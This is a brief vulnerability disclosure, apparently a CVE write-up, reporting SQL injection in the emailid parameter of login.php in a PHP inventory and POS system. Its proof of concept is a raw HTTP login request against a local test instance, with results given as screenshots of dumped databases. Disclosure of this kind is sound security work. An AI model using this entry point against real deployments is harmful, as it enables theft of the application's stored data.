# pos-system has sql injection in login.php

## supplier 
https://code-projects.org/web-based-inventory-and-pos-system-in-php-with-source-code/
## Vulnerability file
login.php

## describe

**Code analysis**   

In the login.php file of pos-system, the emailid parameters are obtained, and the SQL statement is concatenated to the SQL statement without filtering the execution, resulting in SQL injection vulnerabilities and server permissions

![image-2025](https://github.com/asd1238525/cve/blob/main/1773b674-3c47-4e85-9f9d-44be968f83ff.png)


## POC

```
POST /pos/POS_webased/login.php HTTP/1.1
Host: 127.0.0.1:8083
Content-Length: 104
Cache-Control: max-age=0
sec-ch-ua: 
sec-ch-ua-mobile: ?0
sec-ch-ua-platform: ""
Upgrade-Insecure-Requests: 1
Origin: http://127.0.0.1:8083
Content-Type: application/x-www-form-urlencoded
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/116.0.5845.97 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Sec-Fetch-Site: same-origin
Sec-Fetch-Mode: navigate
Sec-Fetch-User: ?1
Sec-Fetch-Dest: document
Referer: http://127.0.0.1:8083/pos/POS_webased/login.php
Accept-Encoding: gzip, deflate
Accept-Language: zh-CN,zh;q=0.9
Cookie: PHPSESSID=d9dritpp9964knv62irmohp3hb
Connection: close

emailid=1%40qq.com&password=1&submit=Sign+In

```

**Result**
![image-2025](https://github.com/asd1238525/cve/blob/main/c335b699-a4c0-4bf0-9a3e-fb977e75597b.png)
Get databases
![image-2025](https://github.com/asd1238525/cve/blob/main/7b936f1d-9543-41c6-8204-2d0f4a9e1020.png)